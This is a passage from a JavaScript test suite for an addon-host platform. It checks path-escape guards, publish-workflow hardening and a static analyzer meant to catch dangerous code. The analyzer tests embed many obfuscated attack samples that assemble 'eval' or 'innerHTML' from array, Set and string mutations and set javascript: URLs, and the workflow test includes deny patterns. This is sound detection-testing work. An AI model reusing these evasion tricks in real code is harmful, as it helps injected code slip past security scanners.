    const disposedCheckRes = await um.checkAllUpdates();
    assert.equal(disposedCheckRes.ok, false);
    assert.equal(disposedCheckRes.reason, 'ERR_UPDATE_MANAGER_DISPOSED');
    const disposedHostRes = await um.applyHostUpdate();
    assert.equal(disposedHostRes.ok, false);
    assert.equal(disposedHostRes.reason, 'ERR_UPDATE_MANAGER_DISPOSED');

    const alloc = createLoopbackPortAllocator({ hostDataDir, pluginsRootDir });
    const binding = { pluginId: 'zerosync-addon', allowLoopback: true, localLoopback: ['api', 'ws'] };
    const allocRes = await runWithZeroSyncSpy('allocateForPlugin', () => alloc.allocateForPlugin(binding, 'api'));
    assert.equal(allocRes.ok, true);
    const relRes = await runWithZeroSyncSpy('releaseForPlugin', () => alloc.releaseForPlugin(binding, 'api'));
    assert.equal(relRes.ok, true);
    const recRes = await runWithZeroSyncSpy('reconcileActiveAddons', () =>
      alloc.reconcileActiveAddons([], { approved: {} }, { strictTrustPolicy: false })
    );
    assert.equal(recRes.ok, true);
    // Re-allocate a distinct target before dispose so clearPersistedStateSync removes live port-leases/<id>.json on disk
    const allocBeforeDispose = await alloc.allocateForPlugin(binding, 'ws');
    assert.equal(allocBeforeDispose.ok, true);
    const liveLeaseFile = path.join(hostDataDir, 'port-leases', 'zerosync-addon.json');
    assert.equal(fs.existsSync(liveLeaseFile), true);
    await alloc.dispose();
    assert.equal(fs.existsSync(liveLeaseFile), false);

    const admin = createHostAdminService({
      addonsDir,
      pluginsRootDir,
      hostDataDir,
      profile: ANTIGRAVITY_HOST_PROFILE,
      githubInstaller: async () => {
        throw new Error('ERR_BUNDLE_SYMLINK_ESCAPE:evil.js');
      },
    });
    const adminErrRes = await admin.installAddonFromGitHub('trusted-owner/zerosync-repo');
    assert.equal(adminErrRes.ok, false);
    assert.equal(adminErrRes.reason, 'ERR_BUNDLE_SYMLINK_ESCAPE');

    const storageErrors = [];
    const st = createStorageV3(null, {
      getHostBridge: () => ({
        writePluginStorage: () => Promise.resolve({ ok: true }),
        getStoragePersistenceMode: () => {
          throw Object.create(null);
        },
      }),
      onError: (scope, msg) => storageErrors.push([scope, msg]),
    });
    const plugStore = st.createPluginStorage('com.ex.nullthrow');
    assert.equal(plugStore.getPersistenceMode(), 'host-file');
    assert.ok(storageErrors.some(([sc, msg]) => sc === 'storage' && msg.includes('[unstringifiable_error]')));
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-44: snapshotRendererBundleInMemoryAsync enforces non-directory root, junction escape, unsafe names, case collision, non-regular entries, and realpath data/ overlap', async () => {
  const tmpDir = makeTempDir('extenra-v600-44-');
  try {
    const validSpec = { format: 'cjs', rootDir: 'dist', entryFile: 'index.js' };

    // 1. Non-directory pluginRootDir rejected in both sync and async snapshot
    const fileRoot = path.join(tmpDir, 'not-a-dir');
    fs.writeFileSync(fileRoot, 'file', 'utf8');
    assert.throws(() => snapshotRendererBundleInMemory(fileRoot, validSpec), /ERR_BUNDLE_SYMLINK_ESCAPE/);
    await assert.rejects(() => snapshotRendererBundleInMemoryAsync(fileRoot, validSpec), /ERR_BUNDLE_SYMLINK_ESCAPE/);

    // 2. Junction inside bundle root rejected by async walkAsync
    const plugDir = path.join(tmpDir, 'plug-a');
    const distDir = path.join(plugDir, 'dist');
    const outsideDir = path.join(tmpDir, 'outside');
    fs.mkdirSync(distDir, { recursive: true });
    fs.mkdirSync(outsideDir, { recursive: true });
    fs.writeFileSync(path.join(distDir, 'index.js'), 'module.exports = {};\n', 'utf8');
    fs.writeFileSync(path.join(outsideDir, 'leak.js'), 'module.exports = {};\n', 'utf8');
    const juncInBundle = path.join(distDir, 'linked');
    fs.symlinkSync(outsideDir, juncInBundle, 'junction');
    await assert.rejects(() => snapshotRendererBundleInMemoryAsync(plugDir, validSpec), /ERR_BUNDLE_SYMLINK_ESCAPE:linked/);
    fs.unlinkSync(juncInBundle);

    // 3. Ancestor junction above pluginRootDir rejected in both sync and async snapshot
    const juncAncestor = path.join(tmpDir, 'junc-parent');
    fs.symlinkSync(plugDir, juncAncestor, 'junction');
    const nestedUnderJunc = path.join(juncAncestor, 'dist');
    assert.throws(() => snapshotRendererBundleInMemory(nestedUnderJunc, { format: 'cjs', rootDir: 'sub', entryFile: 'index.js' }), /ERR_BUNDLE_SYMLINK_ESCAPE/);
    await assert.rejects(() => snapshotRendererBundleInMemoryAsync(nestedUnderJunc, { format: 'cjs', rootDir: 'sub', entryFile: 'index.js' }), /ERR_BUNDLE_SYMLINK_ESCAPE/);
    fs.unlinkSync(juncAncestor);

    // 4. realpath redirecting bundle root outside pluginRootDir or into data/ fails closed
    const origRealpathAsync = fs.promises.realpath;
    const realPlug = await origRealpathAsync.call(fs.promises, plugDir);
    const realDistDir = await origRealpathAsync.call(fs.promises, distDir);
    const realOutsideDir = await origRealpathAsync.call(fs.promises, outsideDir);
    const realIdx = path.resolve(await origRealpathAsync.call(fs.promises, path.join(distDir, 'index.js')));
    fs.promises.realpath = async (p) => {
      if (path.resolve(String(p)) === path.resolve(realDistDir)) return path.join(realPlug, 'data', 'nested');
      return origRealpathAsync.call(fs.promises, p);
    };
    try {
      await assert.rejects(() => snapshotRendererBundleInMemoryAsync(plugDir, validSpec), /ERR_RENDERER_BUNDLE_OVERLAP_FORBIDDEN/);
    } finally {
      fs.promises.realpath = origRealpathAsync;
    }

    fs.promises.realpath = async (p) => {
      if (path.resolve(String(p)) === path.resolve(realDistDir)) return realOutsideDir;
      return origRealpathAsync.call(fs.promises, p);
    };
    try {
      await assert.rejects(() => snapshotRendererBundleInMemoryAsync(plugDir, validSpec), /ERR_BUNDLE_SYMLINK_ESCAPE/);
    } finally {
      fs.promises.realpath = origRealpathAsync;
    }

    // 5. Async walkAsync rejects unsafe segment name (Windows reserved name), sibling case collision, and non-regular entry
    const origReaddirAsync = fs.promises.readdir;
    fs.promises.readdir = async (p, opts) => {
      if (path.resolve(String(p)) === path.resolve(realDistDir)) {
        return [{ name: 'CON.js', isSymbolicLink: () => false }];
      }
      return origReaddirAsync.call(fs.promises, p, opts);
    };
    try {
      await assert.rejects(() => snapshotRendererBundleInMemoryAsync(plugDir, validSpec), /ERR_BUNDLE_UNSAFE_PATH/);
    } finally {
      fs.promises.readdir = origReaddirAsync;
    }

    fs.writeFileSync(path.join(distDir, 'App.js'), 'module.exports = {};\n', 'utf8');
    fs.promises.readdir = async (p, opts) => {
      if (path.resolve(String(p)) === path.resolve(realDistDir)) {
        return [
          { name: 'App.js', isSymbolicLink: () => false },
          { name: 'app.js', isSymbolicLink: () => false },
        ];
      }
      return origReaddirAsync.call(fs.promises, p, opts);
    };
    try {
      await assert.rejects(() => snapshotRendererBundleInMemoryAsync(plugDir, validSpec), /ERR_RENDERER_BUNDLE_CASE_COLLISION/);
    } finally {
      fs.promises.readdir = origReaddirAsync;
      fs.unlinkSync(path.join(distDir, 'App.js'));
    }

    const origLstatAsync = fs.promises.lstat;
    fs.promises.lstat = async (p, opts) => {
      if (path.resolve(String(p)) === realIdx) {
        return {
          dev: 1n,
          ino: 999999n,
          nlink: 1n,
          size: 10n,
          isSymbolicLink: () => false,
          isDirectory: () => false,
          isFile: () => false,
        };
      }
      return origLstatAsync.call(fs.promises, p, opts);
    };
    try {
      await assert.rejects(() => snapshotRendererBundleInMemoryAsync(plugDir, validSpec), /ERR_BUNDLE_SYMLINK_ESCAPE:index\.js/);
    } finally {
      fs.promises.lstat = origLstatAsync;
    }
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-45: npm OIDC Trusted Publishing workflow and root/SDK package.json publish contracts enforce hardening invariants', () => {
  const repoRoot = path.resolve(__dirname, '..', '..');
  const rootPkg = JSON.parse(fs.readFileSync(path.join(repoRoot, 'package.json'), 'utf8'));
  const sdkPkg = JSON.parse(fs.readFileSync(path.join(repoRoot, 'packages', 'sdk', 'package.json'), 'utf8'));
  assert.equal(rootPkg.name, '@extenra/host');
  assert.equal(sdkPkg.name, '@extenra/sdk');
  assert.equal(rootPkg.publishConfig && rootPkg.publishConfig.access, 'public');
  assert.equal(sdkPkg.publishConfig && sdkPkg.publishConfig.access, 'public');
  assert.ok(Array.isArray(rootPkg.files) && rootPkg.files.length >= 10, 'root package.json must declare a files whitelist');
  for (const requiredEntry of ['bin/', 'src/', 'schemas/', 'dist/runtime/', 'scripts/build-remote.js', 'scripts/build-runtime.js', 'packages/sdk/src/js-sink-analyzer.js']) {
    assert.ok(rootPkg.files.includes(requiredEntry), `root package.json files must include ${requiredEntry}`);
  }
  for (const excludedEntry of ['test/', 'docs/', '.github/']) {
    assert.equal(rootPkg.files.includes(excludedEntry), false, `root package.json files must exclude ${excludedEntry}`);
  }

  const wfPath = path.join(repoRoot, '.github', 'workflows', 'publish-npm.yml');
  const yml = fs.readFileSync(wfPath, 'utf8');
  assert.match(yml, /^permissions:\s*\{\s*\}\s*$/m, 'publish-npm.yml must set top-level permissions: {}');
  assert.doesNotMatch(yml, /\bwrite-all\b/);
  assert.doesNotMatch(yml, /\bcontents:\s*write\b/);
  assert.doesNotMatch(yml, /\bpull_request_target\b/);
  assert.doesNotMatch(yml, /\bNODE_AUTH_TOKEN\b/, 'OIDC Trusted Publishing must not inject legacy NODE_AUTH_TOKEN');

  const usesMatches = Array.from(yml.matchAll(/uses:\s*([^\s#]+)/g)).map((m) => m[1]);
  assert.ok(usesMatches.length >= 6, 'publish-npm.yml must pin all actions');
  for (const ref of usesMatches) {
    assert.match(ref, /@[0-9a-f]{40}$/, `publish-npm.yml action ${ref} must be pinned to a 40-char commit SHA`);
  }

  const checkoutCount = (yml.match(/uses:\s*actions\/checkout@/g) || []).length;
  assert.equal(checkoutCount, 1, 'only pack-and-verify job may checkout repository; publish jobs must stay isolated');
  assert.match(yml, /persist-credentials:\s*false/);
  assert.match(yml, /id-token:\s*write/);
  assert.match(yml, /--provenance/);
  assert.match(yml, /node-version:\s*'24'/);

  // Verify no ${{ inputs.* }} or ${{ github.event.* }} direct shell interpolation inside run: commands
  const lines = yml.split(/\r?\n/);
  let inRunBlock = false;
  let runIndent = 0;
  for (const line of lines) {
    const runMatch = /^(\s*)run:\s*(.*)$/.exec(line);
    if (runMatch) {
      const rest = runMatch[2].trim();
      if (rest === '|' || rest === '>') {
        inRunBlock = true;
        runIndent = runMatch[1].length;
      } else {
        assert.equal(/\$\{\{\s*(?:inputs\.|github\.event\.)/.test(rest), false, `unsafe inline run interpolation: ${line}`);
        inRunBlock = false;
      }
      continue;
    }
    if (inRunBlock) {
      if (line.trim() === '') continue;
      const curIndent = /^(\s*)/.exec(line)[1].length;
      if (curIndent <= runIndent) {
        inRunBlock = false;
      } else {
        assert.equal(/\$\{\{\s*(?:inputs\.|github\.event\.)/.test(line), false, `unsafe run block interpolation: ${line}`);
      }
    }
  }

  // Verify publish workflow installs production-only deps, guards main ref, and verifies LF shebangs
  assert.match(yml, /--omit=dev/);
  assert.match(yml, /refs\/heads\/main|github\.ref_name/);
  assert.match(yml, /addon-host\.js/);
  assert.match(yml, /ag-addon\.js/);

  // Verify CLI binaries use LF line endings with zero CR bytes and .gitattributes enforces eol=lf
  for (const binRel of ['bin/addon-host.js', 'packages/sdk/bin/ag-addon.js']) {
    const binBuf = fs.readFileSync(path.join(repoRoot, binRel));
    assert.equal(binBuf.includes(0x0d), false, `${binRel} must not contain CR bytes (CRLF breaks Linux shebang)`);
    assert.equal(binBuf.subarray(0, 20).toString('utf8').startsWith('#!/usr/bin/env node\n'), true, `${binRel} must start with LF node shebang`);
  }
  const gitattrs = fs.readFileSync(path.join(repoRoot, '.gitattributes'), 'utf8');
  assert.match(gitattrs, /bin\/\*\*\s+text\s+eol=lf/);
  assert.match(gitattrs, /packages\/sdk\/bin\/\*\*\s+text\s+eol=lf/);

  // Verify SDK TypeScript declarations export TEST_HOST_SURFACE and every TEST_HOST_ERROR key
  const { TEST_HOST_SURFACE, TEST_HOST_ERROR } = require('../../packages/sdk/src/test-host');
  const indexDts = fs.readFileSync(path.join(repoRoot, 'packages', 'sdk', 'index.d.ts'), 'utf8');
  const testHostDts = fs.readFileSync(path.join(repoRoot, 'packages', 'sdk', 'test-host.d.ts'), 'utf8');
  assert.match(indexDts, /export\s+const\s+TEST_HOST_SURFACE/);
  assert.match(indexDts, /export\s+const\s+TEST_HOST_ERROR/);
  assert.match(testHostDts, /TEST_HOST_SURFACE/);
  assert.match(testHostDts, /TEST_HOST_ERROR/);
  for (const surfaceKey of Object.keys(TEST_HOST_SURFACE)) {
    assert.match(indexDts, new RegExp(`readonly\\s+${surfaceKey}:`), `index.d.ts must declare TEST_HOST_SURFACE.${surfaceKey}`);
  }
  for (const errKey of Object.keys(TEST_HOST_ERROR)) {
    assert.match(indexDts, new RegExp(`readonly\\s+${errKey}:`), `index.d.ts must declare TEST_HOST_ERROR.${errKey}`);
  }

  // Verify public v6.0.0..v6.1.0 release notes pass public hygiene (no internal audit IDs)
  for (const relFile of [
    'RELEASE_NOTES_v6.0.0.md',
    'RELEASE_NOTES_v6.0.1.md',
    'RELEASE_NOTES_v6.0.2.md',
    'RELEASE_NOTES_v6.0.3.md',
    'RELEASE_NOTES_v6.0.4.md',
    'RELEASE_NOTES_v6.1.0.md',
  ]) {
    const relNotes = fs.readFileSync(path.join(repoRoot, 'docs', 'releases', relFile), 'utf8');
    assert.doesNotMatch(relNotes, /\b(?:I-\d{4}|S-\d{4}|T-\d{4}|SEC-\d+|Wave\s+\d+|R1[0-9])\b/);
  }

  // Real isolated npm pack smoke: pack tarball, extract into temp dir, verify contents & CLI/module entry load
  const packDir = makeTempDir('extenra-v600-pack-smoke-');
  try {
    const npmCli = resolveNpmCliScript();
    const packRes = npmCli
      ? spawnSync(process.execPath, [npmCli, 'pack', '--pack-destination', packDir, '--json'], {
          cwd: repoRoot,
          encoding: 'utf8',
          timeout: 30000,
        })
      : spawnSync('npm', ['pack', '--pack-destination', packDir, '--json'], {
          cwd: repoRoot,
          encoding: 'utf8',
          timeout: 30000,
        });
    assert.equal(packRes.status, 0, `npm pack failed: ${packRes.stderr || packRes.stdout}`);
    const tgzName = fs.readdirSync(packDir).find((f) => f.endsWith('.tgz'));
    assert.ok(tgzName, 'npm pack must emit a .tgz archive');
    const extractDir = path.join(packDir, 'extracted');
    fs.mkdirSync(extractDir, { recursive: true });
    const tarEntries = extractTarGzToDir(path.join(packDir, tgzName), extractDir);
    assert.ok(tarEntries.length >= 50, 'packed host archive must include runtime and source entries');
    assert.equal(
      tarEntries.some((e) => /^package\/(?:test|docs|\.github)\//.test(e)),
      false,
      'packed host archive must not leak test/, docs/, or .github/'
    );
    for (const expected of [
      'package/package.json',
      'package/bin/addon-host.js',
      'package/src/index.js',
      'package/dist/runtime/build-manifest.json',
      'package/dist/runtime/tools/build-remote-cli.cjs',
      'package/packages/sdk/dist/acorn.cjs',
      'package/packages/sdk/src/js-sink-analyzer.js',
    ]) {
      assert.ok(tarEntries.includes(expected), `packed host archive missing ${expected}`);
    }
    const packedBinBuf = fs.readFileSync(path.join(extractDir, 'package', 'bin', 'addon-host.js'));
    assert.equal(packedBinBuf.includes(0x0d), false, 'packed bin/addon-host.js must preserve LF endings');
    assert.equal(packedBinBuf.subarray(0, 20).toString('utf8').startsWith('#!/usr/bin/env node\n'), true);
    const cliVer = execFileSync(process.execPath, [path.join(extractDir, 'package', 'bin', 'addon-host.js'), '--version'], {
      cwd: extractDir,
      env: { ...process.env, NODE_PATH: path.join(repoRoot, 'node_modules') },
      encoding: 'utf8',
      timeout: 15000,
    }).trim();
    assert.equal(cliVer, rootPkg.version, 'packed bin/addon-host.js --version must match package.json');
    const entryProbeDir = fs.mkdtempSync(path.join(os.tmpdir(), 'extenra-pack-probe-'));
    const entryProbeFile = path.join(entryProbeDir, 'check-entry.cjs');
    let entryCheck;
    try {
      fs.writeFileSync(
        entryProbeFile,
        "'use strict';\nconst m = require(process.argv[2]);\nif (typeof m.validateAddonManifest !== 'function' || typeof m.createElectronHostLifecyclePort !== 'function') process.exit(2);\nconsole.log('PACK_ENTRY_OK');\n",
        'utf8'
      );
      entryCheck = execFileSync(
        process.execPath,
        [entryProbeFile, path.join(extractDir, 'package')],
        {
          cwd: extractDir,
          env: { ...process.env, NODE_PATH: path.join(repoRoot, 'node_modules') },
          encoding: 'utf8',
          timeout: 15000,
        }
      ).trim();
    } finally {
      fs.rmSync(entryProbeDir, { recursive: true, force: true });
    }
    assert.equal(entryCheck, 'PACK_ENTRY_OK', 'packed @extenra/host package entry must load cleanly');
    const smokeBaseEnv = { ...process.env };
    delete smokeBaseEnv.NODE_V8_COVERAGE;
    const remoteOutCli = path.join(packDir, 'remote-out-cli');
    execFileSync(
      process.execPath,
      [path.join(extractDir, 'package', 'bin', 'addon-host.js'), '--build-remote', '--no-addons', '--out-dir', remoteOutCli],
      {
        cwd: extractDir,
        env: { ...smokeBaseEnv, NODE_PATH: path.join(repoRoot, 'node_modules') },
        encoding: 'utf8',
        timeout: 120000,
      }
    );
    assert.equal(fs.existsSync(path.join(remoteOutCli, 'build-manifest.json')), true, 'packed CLI --build-remote must emit build-manifest.json');
    const remoteOutBundled = path.join(packDir, 'remote-out-bundled');
    execFileSync(
      process.execPath,
      [path.join(extractDir, 'package', 'dist', 'runtime', 'tools', 'build-remote-cli.cjs'), '--no-addons', '--out-dir', remoteOutBundled],
      {
        cwd: extractDir,
        env: { ...smokeBaseEnv, NODE_PATH: '' },
        encoding: 'utf8',
        timeout: 120000,
      }
    );
    assert.equal(fs.existsSync(path.join(remoteOutBundled, 'build-manifest.json')), true, 'packed zero-dep build-remote-cli.cjs must emit build-manifest.json');
  } finally {
    fs.rmSync(packDir, { recursive: true, force: true });
  }
});

test('TC-V600-46: js-sink-analyzer fixed-point converges on large multi-file bundles with push/unshift/Set.add/splice/reverse/+=/loops while preserving soundness', () => {
  const acorn = require('acorn');
  const { analyzeEstreeProgram, analyzeModuleGraph } = require('../../packages/sdk/src/js-sink-analyzer');

  // 1. Realistic 10-module (~40K AST nodes) benign bundle using all 6 mutating constructs must converge cleanly
  const bigFiles = new Map();
  const imports = [];
  for (let m = 0; m < 10; m += 1) {
    const lines = [
      "'use strict';",
      "const arr = ['init']; arr.push('a'); arr.push('b'); arr.unshift('pre'); arr.splice(1, 0, 'mid');",
      "const seen = new Set(); seen.add('k1').add('k2'); Set.prototype.add.call(seen, 'k3');",
      "const ov = []; for (let i = 0; i < 55; i += 1) ov[i] = 'x'; ov.push('y'); ov.reverse();",
      "let text = 'hdr'; text += ':'; text += 'ok';",
      "for (let j = 0; j < 3; j += 1) { arr.push('loop'); text += '!'; }",
    ];
    for (let f = 0; f < 100; f += 1) {
      lines.push(
        `function fn_${m}_${f}(a, b, c) { const local = []; local.push(String(a || '')); let s = 'p'; s += String(b || ''); return { local, s, k: c || 'x' }; }`
      );
    }
    lines.push(`module.exports = { arr, seen, ov, text, run: fn_${m}_0 };`);
    bigFiles.set(`m${m}.js`, lines.join('\n'));
    imports.push(`const m${m} = require('./m${m}.js');`);
  }
  bigFiles.set('index.js', `${imports.join('\n')}\nmodule.exports = { ok: true, out: m0.run(1, 2, 3) };\n`);
  const bigRes = analyzeModuleGraph(bigFiles, 'index.js');
  assert.equal(bigRes.ok, true, `Large benign multi-file bundle must converge without budget overflow: ${bigRes.violations.join('; ')}`);

  // 2. Soundness: repeated literal pushes ('n','n' in innerHTML), unshift, splice, Set.add, +=, pop/shift on strings/nums, reverse+overflow, and closure mutations stay blocked
  const attacks = [
    "const a = []; a.push('i'); a.push('n'); a.push('n'); a.push('e'); a.push('r'); a.push('H'); a.push('T'); a.push('M'); a.push('L'); document.body[a.join('')] = '<b>x</b>';",
    "const a = ['al']; a.unshift('ev'); globalThis[a.join('')]('1');",
    "const a = ['al']; a.splice(0, 0, 'ev'); globalThis[a.join('')]('1');",
    "const s = new Set(); s.add('ev'); s.add('al'); globalThis[[...s].join('')]('1');",
    "let s = 'e'; s += 'v'; s += 'a'; s += 'l'; globalThis[s]('1');",
    "function add() { s += 'al'; } let s = 'ev'; add(); globalThis[s]('1');",
    "let s = 'ev'; function add() { s = 'eval'; } add(); globalThis[s]('1');",
    "const a = ['safe', 'eval']; a.pop(); globalThis[a[0]]('1');",
    "const a = ['safe', 'eval']; a.shift(); globalThis[a[0]]('1');",
    "const a = [101, 118, 97, 108]; a.pop(); globalThis[String.fromCharCode(...a)]('1');",
    "const a = Array.from({ length: 50 }, (_, i) => (i === 49 ? 'eval' : 'x')); a.reverse(); globalThis[a[0]]('1');",
  ];
  for (const code of attacks) {
    const ast = acorn.parse(code, { ecmaVersion: 2025, sourceType: 'script' });
    const singleRes = analyzeEstreeProgram(ast);
    assert.equal(singleRes.ok, false, `Single-file analyzer must block: ${code}`);
    const graphRes = analyzeModuleGraph(new Map([['index.js', code]]), 'index.js');
    assert.equal(graphRes.ok, false, `Module-graph analyzer must block: ${code}`);
  }

  // 3. Cross-module refined arguments across push, unshift, Set.add, splice, and += stay blocked
  const crossAttacks = [
    new Map([
      ['part.js', "module.exports = { p1: 'ev', p2: 'al' };"],
      ['index.js', "const { p1, p2 } = require('./part.js'); const a = []; a.push(p1); a.push(p2); globalThis[a.join('')]('1');"],
    ]),
    new Map([
      ['part.js', "module.exports = { p1: 'ev' };"],
      ['index.js', "const { p1 } = require('./part.js'); const a = ['al']; a.unshift(p1); globalThis[a.join('')]('1');"],
    ]),
    new Map([
      ['part.js', "module.exports = { p1: 'ev', p2: 'al' };"],
      ['index.js', "const { p1, p2 } = require('./part.js'); const s = new Set(); s.add(p1); s.add(p2); globalThis[[...s].join('')]('1');"],
    ]),
    new Map([
      ['part.js', "module.exports = { p1: 'ev' };"],
      ['index.js', "const { p1 } = require('./part.js'); const a = ['al']; a.splice(0, 0, p1); globalThis[a.join('')]('1');"],
    ]),
    new Map([
      ['part.js', "module.exports = { p2: 'al' };"],
      ['index.js', "const { p2 } = require('./part.js'); let s = 'ev'; s += p2; globalThis[s]('1');"],
    ]),
  ];
  for (const bundle of crossAttacks) {
    const res = analyzeModuleGraph(bundle, 'index.js');
    assert.equal(res.ok, false, 'Cross-module mutating sink smuggling must stay blocked');
  }
});

test('TC-V600-47: js-sink-analyzer blocks multi-pass helper/reverse/meta-array/regex-union-callback/DOM-ctor attacks and kills sparse-reverse & regex-union mutations while converging on benign idioms', () => {
  const { analyzeEstreeProgram } = require('../../packages/sdk/src/js-sink-analyzer');

  const scanBoth = (label, code) => {
    const ast = acorn.parse(code, { ecmaVersion: 2025, sourceType: 'script' });
    const singleRes = analyzeEstreeProgram(ast);
    assert.equal(singleRes.ok, false, `Single-file scan must block ${label}`);
    const graphRes = analyzeModuleGraph(new Map([['index.js', code]]), 'index.js');
    assert.equal(graphRes.ok, false, `Module-graph scan must block ${label}`);
  };

  // 1. Multi-pass helper / branch-order / forEach / unshift+push soundness
  scanBoth('helper-2x-push', "const a = []; function add(x) { a.push(x); } add('ev'); add('al'); globalThis[a.join('')]('1');");
  scanBoth('helper-2x-set-add', "const s = new Set(); function add(x) { s.add(x); } add('ev'); add('al'); globalThis[[...s].join('')]('1');");
  scanBoth('helper-2x-plus-eq', "let s = ''; function add(x) { s += x; } add('ev'); add('al'); globalThis[s]('1');");
  scanBoth('reverse-branch-order', "const a = []; if (Math.random() > 0.5) { a.push('al'); } else { a.push('ev'); } a.push('al'); globalThis[a.join('')]('1');");
  scanBoth('foreach-plus-eq', "let s = ''; ['ev', 'al'].forEach((p) => { s += p; }); globalThis[s]('1');");
  scanBoth('unshift-plus-push', "const a = ['v']; a.unshift('e'); a.push('al'); globalThis[a.join('')]('1');");

  // 2. Meta-call / .call / .apply / Reflect.apply / alias / .bind array & TypedArray mutations
  scanBoth('arr-push-call', "const a = []; Array.prototype.push.call(a, 'ev', 'al'); globalThis[a.join('')]('1');");
  scanBoth('arr-push-apply', "const a = []; Array.prototype.push.apply(a, ['ev', 'al']); globalThis[a.join('')]('1');");
  scanBoth('arr-push-reflect-apply', "const a = []; Reflect.apply(Array.prototype.push, a, ['ev', 'al']); globalThis[a.join('')]('1');");
  scanBoth('arr-push-alias', "const a = []; const pushFn = Array.prototype.push; pushFn.call(a, 'ev', 'al'); globalThis[a.join('')]('1');");
  scanBoth('arr-push-bind', "const a = []; const boundPush = Array.prototype.push.bind(a); boundPush('ev'); boundPush('al'); globalThis[a.join('')]('1');");
  scanBoth('arr-unshift-call', "const a = ['al']; Array.prototype.unshift.call(a, 'ev'); globalThis[a.join('')]('1');");
  scanBoth('arr-splice-call', "const a = ['al']; Array.prototype.splice.call(a, 0, 0, 'ev'); globalThis[a.join('')]('1');");
  scanBoth('arr-pop-call', "const a = ['safe', 'eval']; Array.prototype.pop.call(a); globalThis[a[0]]('1');");
  scanBoth('arr-shift-call', "const a = ['safe', 'eval']; Array.prototype.shift.call(a); globalThis[a[0]]('1');");
  scanBoth('arr-reverse-call', "const a = ['al', 'ev']; Array.prototype.reverse.call(a); globalThis[a.join('')]('1');");
  scanBoth('arr-sort-call', "const a = ['al', 'ev']; Array.prototype.sort.call(a, () => -1); globalThis[a.join('')]('1');");
  scanBoth('arr-fill-call', "const a = ['safe']; Array.prototype.fill.call(a, 'eval'); globalThis[a[0]]('1');");
  scanBoth('arr-copyWithin-call', "const a = ['safe', 'eval']; Array.prototype.copyWithin.call(a, 0, 1); globalThis[a[0]]('1');");
  scanBoth('typedarray-set-call', "const u = new Uint8Array(4); Uint8Array.prototype.set.call(u, [101, 118, 97, 108]); globalThis[new TextDecoder().decode(u)]('1');");

  // 3. String|RegExp union + callback fail-closed guard, bound this, Symbol.replace/split/match/matchAll/search
  scanBoth('string-regex-union-callback', "const pat = Math.random() > 2 ? 'NOMATCH' : /x/; const k = ({ y: 'eval', x: 'safe' })['x'.replace(pat, () => 'y')]; globalThis[k]('1');");
  scanBoth('string-regex-union-replaceAll-callback', "const pat = Math.random() > 2 ? 'NOMATCH' : /x/g; const k = ({ y: 'eval', x: 'safe' })['x'.replaceAll(pat, () => 'y')]; globalThis[k]('1');");
  scanBoth('bound-this-callback', "const obj = { v: 'eval' }; function cb() { return this.v; } const k = 'x'.replace('x', cb.bind(obj)); globalThis[k]('1');");
  scanBoth('symbol-replace-call', "const k = ({ [Symbol.replace]: () => 'eval' })[Symbol.replace]('x'); globalThis[k]('1');");
  scanBoth('symbol-split-call', "const k = 'x'.split({ [Symbol.split]: () => ['eval'] })[0]; globalThis[k]('1');");
  scanBoth('symbol-match-call', "const k = 'x'.match({ [Symbol.match]: () => ['eval'] })[0]; globalThis[k]('1');");

  // 4. Non-linear regex .length & slice overflow propagation + DOM constructors (Image/Audio/Option/TrustedTypes/Event)
  scanBoth('nonlinear-regex-length-overflow', "const re = Math.random() > 2 ? /NOMATCH/ : /(a+)+$/; const parts = 'aaa'.split(re); const k = parts.length === 1 ? 'safe' : 'eval'; globalThis[k]('1');");
  scanBoth('image-ctor-src', "const img = new Image(); img.src = 'javascript:alert(1)';");
  scanBoth('audio-ctor-src', "const a = new Audio(); a.src = 'javascript:alert(1)';");
  scanBoth('option-ctor-innerHTML', "const o = new Option(); o.innerHTML = '<img>';");
  scanBoth('trusted-types-create-policy', "trustedTypes.createPolicy('evil', { createHTML: (s) => s });");

  // 5. Sparse overflow array (arrItems.length < 48 + arrOverflow) .reverse() fail-closed guard
  scanBoth('sparse-overflow-reverse-malicious', "const a = ['safe']; a[50] = 'eval'; a.reverse(); globalThis[a[0]]('1');");
  scanBoth('loop-overflow-reverse-malicious', "const a = ['safe']; for (let i = 0; i < 6; i += 1) { a.push(i === 5 ? 'eval' : 'safe'); } a.reverse(); globalThis[a[0]]('1');");
  const benignSparseReverse = analyzeEstreeProgram(
    acorn.parse("const a = ['x']; a[50] = 'y'; a.reverse(); console.log(a.length);", { ecmaVersion: 2025, sourceType: 'script' })
  );
  assert.equal(benignSparseReverse.ok, true, `Benign sparse overflow reverse must converge cleanly: ${benignSparseReverse.violations.join('; ')}`);

  // 6. Cross-module reverse push / Set.add / splice
  const crossReverse = new Map([
    ['m1.js', "const b = require('./m2.js'); module.exports = { run() { b.arr.push('al'); return b.arr.join(''); } };"],
    ['m2.js', "const arr = ['ev']; module.exports = { arr };"],
    ['index.js', "const m1 = require('./m1.js'); globalThis[m1.run()]('1');"],
  ]);
  assert.equal(analyzeModuleGraph(crossReverse, 'index.js').ok, false, 'Cross-module reverse push must be blocked');

  // 7. Expression-level foldOverflow isolation: loop overflow before unrelated Object.assign static literal
  const isolatedAssign = analyzeEstreeProgram(
    acorn.parse(
      "let acc = 'a'; for (let i = 0; i < 10; i += 1) { acc += 'b'; } const cfg = Object.assign({}, { mode: 'safe', count: 1 }); console.log(acc, cfg.mode);",
      { ecmaVersion: 2025, sourceType: 'script' }
    )
  );
  assert.equal(isolatedAssign.ok, true, `Loop overflow must not contaminate subsequent Object.assign static literal: ${isolatedAssign.violations.join('; ')}`);

  // 8. Unconverged module isolation: unrelated benign module must not be tainted
  const benignIdioms = analyzeModuleGraph(
    new Map([
      ['utils.js', "const tags = []; tags.push('a'); tags.push('b'); const seen = new Set(); seen.add('k1'); seen.add('k2'); module.exports = { tags, seen };"],
      ['index.js', "const u = require('./utils.js'); const items = []; for (let i = 0; i < 4; i += 1) { items.push('item-' + i); } console.log(u.tags.length, items.length);"],
    ]),
    'index.js'
  );
  assert.equal(benignIdioms.ok, true, `Benign idioms must pass cleanly: ${benignIdioms.violations.join('; ')}`);
});

test('TC-V600-48: verifyRemoteBundleAst blocks destructuring/catch/param shadowing, computed registerModules, non-freeze args, and inline sanitizer bypasses', () => {
  const wrapPayload = (body) =>
